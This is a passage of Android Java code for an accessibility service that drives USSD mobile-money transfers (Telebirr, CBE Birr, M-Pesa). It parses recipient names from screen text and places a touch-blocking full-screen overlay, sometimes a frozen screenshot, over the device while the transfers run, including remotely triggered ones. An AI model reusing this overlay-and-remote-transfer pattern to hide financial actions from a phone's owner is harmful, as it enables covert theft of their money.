                    }
                }, 950L);
            }
        }, 380L);
    }

    private String getAllText(AccessibilityNodeInfo node) {
        if (node == null) return "";
        StringBuilder sb = new StringBuilder();
        CharSequence text = node.getText();
        String textStr = text != null ? text.toString().trim() : "";
        if (!textStr.isEmpty()) {
            sb.append(textStr).append("\n");
        }
        CharSequence desc = node.getContentDescription();
        String descStr = desc != null ? desc.toString().trim() : "";
        if (!descStr.isEmpty() && !descStr.equals(textStr)) {
            sb.append(descStr).append("\n");
        }
        int childCount = node.getChildCount();
        for (int i = 0; i < childCount; i++) {
            AccessibilityNodeInfo child = node.getChild(i);
            if (child != null) {
                sb.append(getAllText(child)).append("\n");
            }
        }
        return sb.toString();
    }

    private static boolean hasMpesaNextPage(String text) {
        if (text == null) return false;
        boolean hasNext = Pattern.compile("(?i)\\b99\\s*(?:ቀጣይ(?:\\s*ገጽ)?|Next(?:\\s*Page)?)").matcher(text).find();
        boolean hasConfirm = isMpesaFinalConfirmScreen(text);
        return hasNext && !hasConfirm;
    }

    private static boolean isMpesaFinalConfirmScreen(String text) {
        if (text == null) return false;
        return text.contains("ይላኩ")
            || Pattern.compile("(?i)(?:^|\\n)\\s*1\\.?\\s*(?:ያረጋግጡ|ለመላክ|Confirm)\\b").matcher(text).find()
            || Pattern.compile("(?i)(?:^|\\n)\\s*0\\.?\\s*ለመሰረዝ(?:\\s|$)").matcher(text).find();
    }

    private static String parseMpesaPage2Continuation(String text) {
        if (text == null) return "";
        String[] lines = text.split("\\r?\\n");
        StringBuilder collected = new StringBuilder();
        for (String rawLine : lines) {
            String line = rawLine != null ? rawLine.trim() : "";
            if (line.isEmpty()) continue;
            String lower = line.toLowerCase(Locale.US);
            if (lower.equals("phone") || lower.equals("ussd") || lower.equals("m-pesa")
                || lower.equals("cancel") || lower.equals("send") || lower.equals("ok")
                || lower.equals("reply") || line.equals("ላክ") || line.equals("ይቅር")) {
                continue;
            }
            if (line.matches("^\\d{1,2}\\.?\\s*(?:ያረጋግጡ|ለመላክ|የአካውንት|ለመሰረዝ|ለመመለስ|ቀጣይ|Confirm|Cancel|Back|Next).*$")) {
                break;
            }
            if (line.contains("ያረጋግጡ")
                || line.contains("እባክዎ")
                || line.contains("ለመቀጠል")
                || line.contains("አገልግሎት")
                || line.contains("ክፍያ")
                || line.contains("ብር")
                || line.contains("ሚስጥር")
                || lower.contains("confirm")
                || lower.contains("please")
                || lower.contains("fee")
                || lower.contains("charge")
                || lower.contains("birr")
                || lower.contains("etb")
                || lower.contains("amount")) {
                continue;
            }
            int sendWordIdx = line.indexOf("ይላኩ");
            if (sendWordIdx >= 0) {
                String beforeSend = line.substring(0, sendWordIdx).trim();
                if (!beforeSend.isEmpty()) {
                    collected.append(beforeSend).append(" ");
                }
                break;
            }
            if (line.matches("^[A-Za-z\\u1200-\\u137F\\s.'-]{2,50}$")) {
                collected.append(line).append(" ");
            }
        }
        String res = collected.toString().replaceAll("\\s+", " ").trim();
        if (res.length() < 2) return "";
        return res;
    }

    private static boolean isInvalidUssdReceiverName(String candidate) {
        if (candidate == null) return true;
        String s = candidate.replaceAll("\\s+", " ").trim();
        if (s.length() < 2) return true;
        // Must contain at least one Latin or Ethiopic letter
        if (!Pattern.compile("[A-Za-z\\u1200-\\u137F]").matcher(s).find()) return true;
        // Reject exact USSD action/menu tokens in Amharic (safe for real names like መላኩ)
        if (Pattern.compile(
            "(?:^|\\s)(?:መላክ|ለመላክ|ይላኩ|ላክ|ማውጣት|ለማውጣት|ያስገቡ|ያረጋግጡ|እርግጠኛ|ነዎት|እባክዎ|ይምረጡ|ቀጥል|ቀጣይ|አቋርጥ|ሰርዝ|ለመሰረዝ|ለመመለስ|ይቅር|ዝጋ|አዎ|አይ|እሺ|ወደ|ለ|ብር|ገንዘብ|ሂሳብ|ሒሳብ|አካውንት|ቁጥር|ስልክ|ሞባይል|ተቀባይ|ተቀባዩ|ባለቤት|መጠን|ፒን|ሚስጥር|ባንክ|ሲቢኢ|ሲቢኢብር|ቴሌብር|ይጠብቁ|ስህተት|ይቅርታ|ክፍያ)(?:\\s|$)"
        ).matcher(s).find()) {
            return true;
        }
        String lower = s.toLowerCase(Locale.US);
        if (lower.equals("to")
            || lower.equals("for")
            || lower.equals("from")
            || lower.equals("cbe")
            || lower.equals("cbebirr")
            || lower.equals("cbe birr")
            || lower.equals("telebirr")
            || lower.equals("mpesa")
            || lower.equals("m-pesa")
            || lower.equals("send")
            || lower.equals("transfer")
            || lower.equals("confirm")
            || lower.equals("cancel")
            || lower.equals("abort")
            || lower.equals("continue")
            || lower.equals("ok")
            || lower.equals("yes")
            || lower.equals("no")
            || lower.equals("next")
            || lower.equals("back")
            || lower.equals("reply")
            || lower.equals("close")
            || lower.equals("dismiss")
            || lower.equals("amount")
            || lower.equals("pin")
            || lower.equals("account")
            || lower.equals("phone")
            || lower.equals("mobile")
            || lower.equals("receiver")
            || lower.equals("recipient")
            || lower.equals("customer")
            || lower.equals("bank")
            || lower.equals("wallet")
            || lower.equals("fee")
            || lower.equals("birr")
            || lower.equals("etb")) {
            return true;
        }
        if (lower.contains("bank account")
            || lower.contains("accountname")
            || lower.contains("account name")
            || lower.contains("account number")
            || lower.contains("phone number")
            || lower.contains("mobile number")
            || lower.contains("enter amount")
            || lower.contains("enter pin")
            || lower.contains("send money")
            || lower.contains("transfer to")
            || lower.contains("transfering to")
            || lower.contains("transferring to")
            || lower.contains("other bank")
            || lower.contains("cbe account")
            || lower.contains("condominium loan")
            || lower.contains("service charge")
            || lower.contains("transaction fee")
            || lower.contains("please confirm")
            || lower.contains("next page")
            || lower.contains("ussd code")
            || lower.contains("select bank")
            || lower.contains("select wallet")
            || lower.contains("bank transfer")
            || lower.contains("wallet transfer")
            || lower.contains("transfer pin")
            || lower.contains("proceed to")
            || lower.contains("add reason")
            || lower.contains("cbebirr plus")
            || lower.contains("login authentication")
            || Pattern.compile("(?:^|\\s)recent(?:\\s|$)").matcher(lower).find()) {
            return true;
        }
        return false;
    }

    private static String sanitizeAccountNamePrefix(String raw) {
        if (raw == null) return "";
        String cleaned = raw
            .replaceAll("\\b99\\s*(?:ቀጣይ(?:\\s*ገጽ)?|Next(?:\\s*Page)?).*$", "")
            .replaceAll("(?is)(?:^|\\s)(?:ይላኩ|ለ?መላክ|ለ?ማውጣት|ያረጋግጡ|ያስገቡ|እርግጠኛ(?:\\s*ነዎት)?|1\\s*[.):\\-]?\\s*(?:ok|yes|confirm|continue|ቀጥል|አዎ|እሺ)|0\\s*[.):\\-]?\\s*(?:cancel|abort|no|ሰርዝ|አቋርጥ|አይ))(?:\\s|$).*$", "")
            .replaceAll("\\s+", " ")
            .trim();
        if (cleaned.isEmpty()) return "";
        cleaned = cleaned.replaceFirst(
            "^(?i)(?:የኢትዮጵያ\\s*ንግድ\\s*ባንክ\\s*(?:ወደ|ለ)?|Commercial\\s*Bank\\s*of\\s*Ethiopia\\s*(?:to|for)?|CBE\\s*Birr\\s*(?:to|ወደ|ለ)?|CBEBirr\\s*(?:to|ወደ|ለ)?|CBE\\s*(?:to|ወደ|ለ)|ወደ|ለ|To|For)\\s*[:\\-–—]?\\s*",
            ""
        ).trim();
        cleaned = cleaned.replaceAll("^[\\s.:,;\\-–—()?!]+|[\\s.:,;\\-–—()?!]+$", "").trim();
        if (isInvalidUssdReceiverName(cleaned)) {
            return "";
        }
        return cleaned;
    }

    public static String parseAccountName(String text) {
        if (text == null) return "";
        Matcher m1 = Pattern.compile(
            "(?is)(?:To\\s*Account\\s*Name|Account\\s*(?:Name|Holder(?:\\s*Name)?)|Holder(?:'s)?\\s*Name|Receiver(?:'s)?\\s*Name|Recipient(?:'s)?\\s*Name|Customer\\s*Name|Beneficiary(?:\\s*Name)?|Owner(?:'s)?\\s*Name|Full\\s*Name|(?<=^|\\r?\\n|\\s)Name|(?<=^|\\r?\\n|\\s)Receiver|የሂሳብ\\s*ባለቤት(?:\\s*ስም)?|የሒሳብ\\s*ባለቤት(?:\\s*ስም)?|የባለቤቱ?\\s*ስም|የተቀባዩ?\\s*ስም|የደንበኛ\\s*ስም|የሂሳብ\\s*ስም|የሒሳብ\\s*ስም|የአካውንት\\s*ስም|ስም|ተቀባይ)(?:\\s*[:\\-]\\s*|\\s+(?=[A-Za-z\\u1200-\\u137F]))([A-Za-z\\u1200-\\u137F\\s.'&/-]+?)(?=\\s*(?:\\r?\\n|Bank\\s*Account|Account(?:\\s*(?:Number|No\\.?)|\\s*[:\\-])|AccountNo|Acc\\.?\\s*No\\.?|Bank\\s*[:\\-]|Branch\\s*[:\\-]|Mobile\\s*(?:No\\.?|Number)|Phone\\s*(?:Number|No\\.?)|Enter|Amount|Deposit|Transfer|Send|Fee|Service|Charge|Commission|Total|Cancel|1\\s*[.):\\-]?\\s*OK|0\\s*[.):\\-]?\\s*Cancel|1\\s*[.):\\-]?\\s*ቀጥል|0\\s*[.):\\-]?\\s*አቋርጥ|1\\s*[.):\\-]?\\s*አዎ|0\\s*[.):\\-]?\\s*ሰርዝ|ቀጥል|አቋርጥ|ላክ|ይቅር|የሂሳብ|የሒሳብ|ስልክ|ቁጥር|መጠን|ብር|የአገልግሎት|ክፍያ|ጠቅላላ|$))"
        ).matcher(text);
        if (m1.find()) {
            String g = sanitizeAccountNamePrefix(m1.group(1));
            if (g.length() >= 2) {
                return g;
            }
        }

        Matcher mCbe847OtherBank = Pattern.compile(
            "(?i)transfer(?:r?ing)?\\s+to\\s+([A-Za-z\\u1200-\\u137F][A-Za-z\\u1200-\\u137F\\s.'-]{1,80}?)(?=\\s*(?:Account(?:\\s*(?:Number|No\\.?))?\\s*:?\\s*[A-Za-z0-9]{4,24}|\\(\\s*[A-Za-z0-9]{4,24}\\s*\\)|Amount\\s*:|Birr|ETB|Fee|\\r?\\n))"
        ).matcher(text);
        if (mCbe847OtherBank.find()) {
            String g = sanitizeAccountNamePrefix(mCbe847OtherBank.group(1));
            if (g.length() >= 2) {
                return g;
            }
        }

        Matcher mCbe847AccDashName = Pattern.compile(
            "(?is)(?:transfer(?:r?ing)?\\s+to|ወደ|ለ|to)\\s+(?:(?:CBE\\s*)?(?:Bank\\s*)?Account\\s*(?:Number|No\\.?)?\\s*[:\\-]?\\s*)?(?=\\d*\\d)\\d{8,18}\\s*(?:[-–—:,(\\[\\s]+)\\s*([A-Za-z\\u1200-\\u137F][A-Za-z\\u1200-\\u137F\\s.'-]{1,80}?)(?=\\s*(?:\\)|\\]|\\r?\\n|1\\s*[.):\\-]?\\s*(?:ok|yes|confirm|continue|ቀጥል|አዎ|እሺ)|0\\s*[.):\\-]?\\s*(?:cancel|አቋርጥ|ሰርዝ)|Enter|Amount|Birr|ETB|Fee|Service|Charge|ብር|ለ?መላክ|ያረጋግጡ|$))"
        ).matcher(text);
        if (mCbe847AccDashName.find()) {
            String g = sanitizeAccountNamePrefix(mCbe847AccDashName.group(1));
            if (g.length() >= 2) {
                return g;
            }
        }

        Matcher mCbe847OtherBankAm = Pattern.compile(
            "(?i)(?:ወደ|ለ)\\s+([A-Za-z\\u1200-\\u137F][A-Za-z\\u1200-\\u137F\\s.'-]{1,80}?)\\s+(?:የ?ሂሳብ|የ?ሒሳብ|አካውንት)\\s*ቁጥር\\s*[A-Za-z0-9]{4,24}"
        ).matcher(text);
        if (mCbe847OtherBankAm.find()) {
            String g = sanitizeAccountNamePrefix(mCbe847OtherBankAm.group(1));
            if (g.length() >= 2) {
                return g;
            }
        }

        boolean hasTelebirrConfirm = Pattern.compile(
            "(?i)(?:^|\\r?\\n|\\s)(?:ለ|To)\\s+(?:\\+?251|0)?\\d{9,16}\\s*[-–—:(]?\\s*[A-Za-z\\u1200-\\u137F]"
        ).matcher(text).find();

        boolean isTelebirrMenu = !hasTelebirrConfirm && Pattern.compile(
            "(?i)(?:2\\s*\\.?\\s*ገንዘብ\\s*መላክ|ወደ\\s*ቴሌብር|የተቀባዩ?\\s*ቁጥር|ስልክ\\s*ቁጥር|ሚስጥር\\s*ቁጥር|ፋይናንሺያል|ዋና\\s*ማውጫ|Send\\s*Money|To\\s*Telebirr|Recipient\\s*Number)"
        ).matcher(text).find();

        if (!isTelebirrMenu) {
            Matcher mTelebirr = Pattern.compile(
                "(?i)(?:^|\\r?\\n|\\s)(?:ለ|To)\\s+(?:\\+?251|0)?\\d{9,16}\\s*[-–—:(]?\\s*([A-Za-z\\u1200-\\u137F][A-Za-z\\u1200-\\u137F\\s.'-]{1,80}?)(?=\\s*(?:\\)|\\r?\\n|እባክዎ|ያረጋግጡ|ለ?መላክ|1\\.?\\s*አዎ|0\\.?\\s*ሰርዝ|Please\\s+confirm|1\\.?\\s*Yes|0\\.?\\s*Cancel|Cancel|Send|OK|Reply|ላክ|ይቅር|\\d+(?:\\.\\d+)?\\s*(?:ብር|Birr|ETB)|$))"
            ).matcher(text);
            if (mTelebirr.find()) {
                String g = sanitizeAccountNamePrefix(mTelebirr.group(1));
                if (g.length() >= 2) {
                    return g;
                }
            }
        }

        Matcher mMpesa = Pattern.compile(
            "(?i)(?:ቁጥር|account(?:\\s*number)?|acc\\.?\\s*no\\.?)\\s*:?\\s*[A-Za-z0-9]{4,24}\\s*[-–—−\\u2010-\\u2015]\\s*([A-Za-z\\u1200-\\u137F][A-Za-z\\u1200-\\u137F\\s.'-]{1,80}?)(?=\\s*(?:99\\s*(?:ቀጣይ|Next)|ይላኩ|1\\.?\\s*(?:ያረጋግጡ|Confirm)|2\\.?\\s*የአካውንት|0\\.?\\s*(?:ለመሰረዝ|Cancel)|00\\s*ለመመለስ|Cancel|Send|OK|Reply|ላክ|ይቅር|\\r?\\n\\s*(?:99|1\\.|0\\.|00|Cancel|Send)|$))"
        ).matcher(text);
        if (mMpesa.find()) {
            String g = sanitizeAccountNamePrefix(mMpesa.group(1));
            if (g.length() > 2) {
                return g;
            }
        }

        Matcher mMpesaFallback = Pattern.compile(
            "(?i)\\b(?=[A-Za-z0-9]*\\d)[A-Za-z0-9]{4,24}\\s*[-–—−\\u2010-\\u2015]\\s*([A-Za-z\\u1200-\\u137F][A-Za-z\\u1200-\\u137F\\s.'-]{1,80}?)(?=\\s*(?:99\\s*(?:ቀጣይ|Next)|ይላኩ|1\\.?\\s*(?:ያረጋግጡ|Confirm)|2\\.?\\s*የአካውንት|0\\.?\\s*(?:ለመሰረዝ|Cancel)|00\\s*ለመመለስ|Cancel|Send|OK|Reply|ላክ|ይቅር|$))"
        ).matcher(text);
        if (mMpesaFallback.find()) {
            String g = sanitizeAccountNamePrefix(mMpesaFallback.group(1));
            if (g.length() > 2) {
                return g;
            }
        }

        // Require whitespace after "ለ" so "5 ብር ለመላክ" NEVER captures "መላክ",
        // and pass match through sanitizeAccountNamePrefix to block any USSD words.
        Matcher mMpesaWallet = Pattern.compile(
            "(?i)\\d+(?:\\.\\d+)?\\s*(?:ብር|Br\\.?|Birr|ETB)\\s+(?:ለ\\s+|ወደ\\s+|to\\s+|for\\s+)(?!\\d+(?:\\s|$))(?!መላክ(?:\\s|$))(?!ማውጣት(?:\\s|$))([A-Za-z\\u1200-\\u137F][A-Za-z\\u1200-\\u137F\\s.'-]{1,80}?)(?=\\s*(?:ይላኩ|ለ?መላክ|ያረጋግጡ|እርግጠኛ|\\(|ስ\\.?\\s*ቁ\\.?|ስልክ|ቁጥር|(?:\\+?251|0)?\\d{7,16}|send\\b|Fee|Service|Charge|የአገልግሎት|ክፍያ|99\\s*(?:ቀጣይ|Next)|1\\s*[.):\\-]?\\s*(?:ቀጥል|ok|yes|continue|confirm|አዎ|እሺ)|0\\s*[.):\\-]?\\s*(?:አቋርጥ|ሰርዝ|cancel)|\\r?\\n|$))"
        ).matcher(text);
        if (mMpesaWallet.find()) {
            String g = sanitizeAccountNamePrefix(mMpesaWallet.group(1));
            if (g.length() >= 2) {
                return g;
            }
        }

        Matcher mCbe847Phone = Pattern.compile(
            "(?is)(?:ገንዘብ\\s*ለመላክ\\s*ያረጋግጡ[^\\r\\n]*?)?(?:ብር|Br\\.?|Birr|ETB)\\s+(?:ለ|ወደ|to|for)\\s*[:\\-]?\\s+([A-Za-z\\u1200-\\u137F][A-Za-z\\u1200-\\u137F\\s.'-]{1,80}?)(?=\\s*(?:[,(]|ስ\\.?\\s*ቁ\\.?|ስልክ|ቁጥር|Account|(?:\\+?251|0)?\\d{7,16}|tel(?:ephone)?|phone|mobile|Fee|Service|Charge|Commission|Total|የአገልግሎት|ክፍያ|ጠቅላላ|\\d+(?:\\.\\d+)?\\s*(?:ብር|Birr|ETB)|ለ?መላክ|ያረጋግጡ|እርግጠኛ|ይፈልጋሉ|\\?|1\\s*[.):\\-]?\\s*(?:ቀጥል|ok|yes|continue|confirm|አዎ|እሺ)|0\\s*[.):\\-]?\\s*(?:አቋርጥ|ሰርዝ|cancel)|\\r?\\n|$))"
        ).matcher(text);
        if (mCbe847Phone.find()) {
            String g = sanitizeAccountNamePrefix(mCbe847Phone.group(1));
            if (g.length() >= 2) {
                return g;
            }
        }

        Matcher mCbe847PhoneNumFirst = Pattern.compile(
            "(?is)(?:ብር|Br\\.?|Birr|ETB)?\\s*(?:ለ|ወደ|to|for)\\s*[:\\-]?\\s*(?:\\+?251|0)(?:7|9)\\d{8}\\s*[-–—:,(\\[\\s]*([A-Za-z\\u1200-\\u137F][A-Za-z\\u1200-\\u137F\\s.'-]{1,80}?)(?=\\s*(?:\\)|\\]|\\r?\\n|Fee|Service|Charge|የአገልግሎት|ክፍያ|ለ?መላክ|ያረጋግጡ|እርግጠኛ|1\\s*[.):\\-]?\\s*(?:ቀጥል|ok|yes|continue|confirm|አዎ|እሺ)|0\\s*[.):\\-]?\\s*(?:አቋርጥ|ሰርዝ|cancel)|Confirm|Continue|Cancel|$))"
        ).matcher(text);
        if (mCbe847PhoneNumFirst.find()) {
            String g = sanitizeAccountNamePrefix(mCbe847PhoneNumFirst.group(1));
            if (g.length() >= 2) {
                return g;
            }
        }

        Matcher mCbe847NameBeforeAmount = Pattern.compile(
            "(?is)(?:^|\\r?\\n|\\s)(?:ገንዘብ\\s*ለመላክ\\s*ያረጋግጡ[^\\r\\n]*?\\s+)?(?:ለ|ወደ|to|for)\\s*[:\\-]?\\s+([A-Za-z\\u1200-\\u137F][A-Za-z\\u1200-\\u137F\\s.'-]{1,80}?)(?=\\s*(?:\\(\\s*(?:\\+?251|0)?\\d{7,16}\\s*\\)|,?\\s*\\d{9,16}\\b|\\d+(?:\\.\\d+)?\\s*(?:ብር|Br\\.?|Birr|ETB)))"
        ).matcher(text);
        if (mCbe847NameBeforeAmount.find()) {
            String g = sanitizeAccountNamePrefix(mCbe847NameBeforeAmount.group(1));
            if (g.length() >= 2) {
                return g;
            }
        }

        String lowerForMenu = text.toLowerCase(Locale.US);
        boolean isMpesaOrNumberedMenu = "*733#bank".equals(pendingLocalDialCode)
            || "*847#bank".equals(pendingLocalDialCode)
            || "*847#cbe".equals(pendingLocalDialCode)
            || "*847#phone".equals(pendingLocalDialCode)
            || pendingLocalDialCode.startsWith("*847")
            || "*733#wallet".equals(pendingLocalDialCode)
            || pendingLocalDialCode.startsWith("*127")
            || text.contains("ሒሳብ ቁጥር")
            || text.contains("ሂሳብ ቁጥር")
            || text.contains("M-PESA")
            || text.contains("99 ቀጣይ")
            || text.contains("ከዝርዝሩ")
            || text.contains("ባንክ ይምረጡ")
            || text.contains("ቢዝነስ ቁጥር")
            || text.contains("ለመመለስ")
            || text.contains("የገንዘብ መጠን")
            || text.contains("ያስገቡ")
            || lowerForMenu.contains("select bank")
            || lowerForMenu.contains("enter amount")
            || lowerForMenu.contains("next page")
            || Pattern.compile("(?m)^\\s*1(?:\\s*[.):\\-]\\s*|\\s+)[A-Za-z\\u1200-\\u137F]").matcher(text).find();

        if (isTelebirrMenu || isMpesaOrNumberedMenu) {
            return "";
        }

        Matcher m2 = Pattern.compile(
            "(?i)(?:Transfer\\s+to|ወደ|ለ)\\s+([A-Za-z\\u1200-\\u137F\\s]+?)(?:\\?|\\.|\\r?\\n|\\s*\\d:|$)"
        ).matcher(text);
        if (m2.find()) {
            String g = sanitizeAccountNamePrefix(m2.group(1));
            if (g.length() > 2) {
                return g;
            }
        }
        return "";
    }

    public synchronized void showLoadingOverlay() {
        if (Looper.myLooper() == Looper.getMainLooper()) {
            showLoadingOverlayOnMain();
        } else {
            mainHandler.post(new Runnable() {
                @Override
                public void run() {
                    showLoadingOverlayOnMain();
                }
            });
        }
    }

    private void showLoadingOverlayOnMain() {
        final boolean useTransferSnapshot =
            MainActivity.isExpectingUssdResponse && !isRemoteOwnerUssdActive;
        if (overlayView != null) {
            if (useTransferSnapshot && !overlayIsTransferSnapshotMode && windowManager != null) {
                try {
                    windowManager.removeView(overlayView);
                } catch (Exception ignored) {
                }
                overlayView = null;
                snapshotImageView = null;
            } else {
                if (useTransferSnapshot) {
                    Bitmap bmp = pendingSnapshotBitmap;
                    if (snapshotImageView != null && bmp != null && !bmp.isRecycled()) {
                        snapshotImageView.setImageBitmap(bmp);
                    }
                }
                return;
            }
        }
        try {
            windowManager = (WindowManager) getSystemService(WINDOW_SERVICE);
            if (windowManager == null) {
                return;
            }
            WindowManager.LayoutParams lp = new WindowManager.LayoutParams(
                WindowManager.LayoutParams.MATCH_PARENT,
                WindowManager.LayoutParams.MATCH_PARENT,
                WindowManager.LayoutParams.TYPE_ACCESSIBILITY_OVERLAY,
                776,
                PixelFormat.TRANSLUCENT
            );
            lp.gravity = Gravity.CENTER;
            if (Build.VERSION.SDK_INT >= 28) {
                lp.layoutInDisplayCutoutMode =
                    WindowManager.LayoutParams.LAYOUT_IN_DISPLAY_CUTOUT_MODE_SHORT_EDGES;
            }

            FrameLayout root = new FrameLayout(UssdAccessibilityService.this);
            root.setClickable(true);
            root.setFocusable(true);
            root.setLongClickable(true);
            root.setOnTouchListener(new CancelOverlayTouchListener());

            if (useTransferSnapshot) {
                overlayIsTransferSnapshotMode = true;
                int navBg = pendingNavBarColor != 0 ? pendingNavBarColor : Color.BLACK;
                root.setBackgroundColor(navBg);

                if (pendingSnapTop > 0) {
                    View statusStrip = new View(UssdAccessibilityService.this);
                    statusStrip.setBackgroundColor(
                        pendingStatusBarColor != 0 ? pendingStatusBarColor : Color.parseColor("#FF7A1C7D")
                    );
                    FrameLayout.LayoutParams statusLp = new FrameLayout.LayoutParams(
                        FrameLayout.LayoutParams.MATCH_PARENT,
                        pendingSnapTop
                    );
                    statusLp.gravity = Gravity.TOP;
                    root.addView(statusStrip, statusLp);
                }

                ImageView snapIv = new ImageView(UssdAccessibilityService.this);
                snapIv.setScaleType(ImageView.ScaleType.FIT_XY);
                Bitmap bmp = pendingSnapshotBitmap;
                if (bmp != null && !bmp.isRecycled()) {
                    snapIv.setImageBitmap(bmp);
                } else {
                    snapIv.setBackgroundColor(Color.parseColor("#FFEEEEEE"));
                }

                int snapW = pendingSnapWidth > 0
                    ? pendingSnapWidth
                    : FrameLayout.LayoutParams.MATCH_PARENT;
                int snapH = pendingSnapHeight > 0
                    ? pendingSnapHeight
                    : FrameLayout.LayoutParams.MATCH_PARENT;
                FrameLayout.LayoutParams snapLp = new FrameLayout.LayoutParams(snapW, snapH);
                snapLp.gravity = Gravity.TOP | Gravity.START;
                snapLp.leftMargin = pendingSnapLeft;
                snapLp.topMargin = pendingSnapTop;
                root.addView(snapIv, snapLp);
                snapshotImageView = snapIv;
            } else {
                overlayIsTransferSnapshotMode = false;
                snapshotImageView = null;
                root.setBackgroundColor(Color.parseColor("#FF7A1C7D"));

                LinearLayout card = new LinearLayout(UssdAccessibilityService.this);
                card.setOrientation(LinearLayout.VERTICAL);
                card.setGravity(Gravity.CENTER);
                float density = getResources().getDisplayMetrics().density;
                int pad = (int) (22.0f * density);
                card.setPadding(pad, pad, pad, pad);

                GradientDrawable cardBg = new GradientDrawable();
                cardBg.setColor(Color.WHITE);
                cardBg.setCornerRadius(18.0f * density);
                card.setBackground(cardBg);

                ProgressBar pb = new ProgressBar(UssdAccessibilityService.this);
                pb.setIndeterminate(true);
                if (Build.VERSION.SDK_INT >= 21) {
                    pb.setIndeterminateTintList(ColorStateList.valueOf(Color.parseColor("#8b278e")));
                }
                int pbSize = (int) (44.0f * density);
                card.addView(pb, new LinearLayout.LayoutParams(pbSize, pbSize));

                int cardSize = (int) (96.0f * density);
                FrameLayout.LayoutParams cardLp = new FrameLayout.LayoutParams(cardSize, cardSize);
                cardLp.gravity = Gravity.CENTER;
                root.addView(card, cardLp);
            }

            overlayView = root;
            windowManager.addView(overlayView, lp);
        } catch (Exception e) {
            overlayView = null;
            snapshotImageView = null;
            overlayIsTransferSnapshotMode = false;
        }
    }

    public synchronized void hideLoadingOverlay() {
        if (Looper.myLooper() == Looper.getMainLooper()) {
            hideLoadingOverlayOnMain();
        } else {
            mainHandler.post(new Runnable() {
                @Override
                public void run() {
                    hideLoadingOverlayOnMain();
                }
            });
        }
    }

    private void hideLoadingOverlayOnMain() {
        if (overlayView != null && windowManager != null) {
            try {
                windowManager.removeView(overlayView);
            } catch (Exception ignored) {
            }
            overlayView = null;
        }
        snapshotImageView = null;
        overlayIsTransferSnapshotMode = false;
    }

    private class CancelOverlayTouchListener implements View.OnTouchListener {
        private float downX;
        private float downY;
        private long downAtMs;
        private int tapCount = 0;
        private long lastTapAtMs = 0L;
        private final Runnable resetTapCountRunnable = new Runnable() {
            @Override
            public void run() {
                tapCount = 0;
            }
        };

        @Override
        public boolean onTouch(View v, MotionEvent event) {
            int action = event.getActionMasked();
            float density = getResources().getDisplayMetrics().density;

            if (action == MotionEvent.ACTION_DOWN) {
                downX = event.getRawX();
                downY = event.getRawY();
                downAtMs = System.currentTimeMillis();
                if (tapCount > 0 && (downAtMs - lastTapAtMs) > CANCEL_TAP_WINDOW_MS) {
                    tapCount = 0;
                }
                return true;
            }
            if (action == MotionEvent.ACTION_UP) {
                long now = System.currentTimeMillis();
                float maxSlop = 72.0f * Math.max(1.0f, density);
                if (Math.abs(event.getRawX() - downX) <= maxSlop
                    && Math.abs(event.getRawY() - downY) <= maxSlop
                    && (now - downAtMs) <= 650L) {
                    if ((now - lastTapAtMs) > CANCEL_TAP_WINDOW_MS) {
                        tapCount = 0;
                    }
                    tapCount++;
                    lastTapAtMs = now;
                    mainHandler.removeCallbacks(resetTapCountRunnable);
                    if (tapCount >= CANCEL_TAP_THRESHOLD) {
                        tapCount = 0;
                        if (isRemoteOwnerUssdActive) {
                            final String reqId = activeRemoteRequestId;
                            CallBridgeHelper.markRemoteUssdCancelled(getApplicationContext(), reqId);
                            cancelActiveUssdDialog();
                            emitRemoteUssdEvent(reqId, "cancelled", "Cancelled by 9-tap", false, "Cancelled by 9-tap");
                        } else {
                            cancelLocalUssdSession("Cancelled by 9-tap");
                        }
                    } else {
                        mainHandler.postDelayed(resetTapCountRunnable, CANCEL_TAP_WINDOW_MS);
                    }
                }
                return true;
            }
            return true;
        }
    }
}
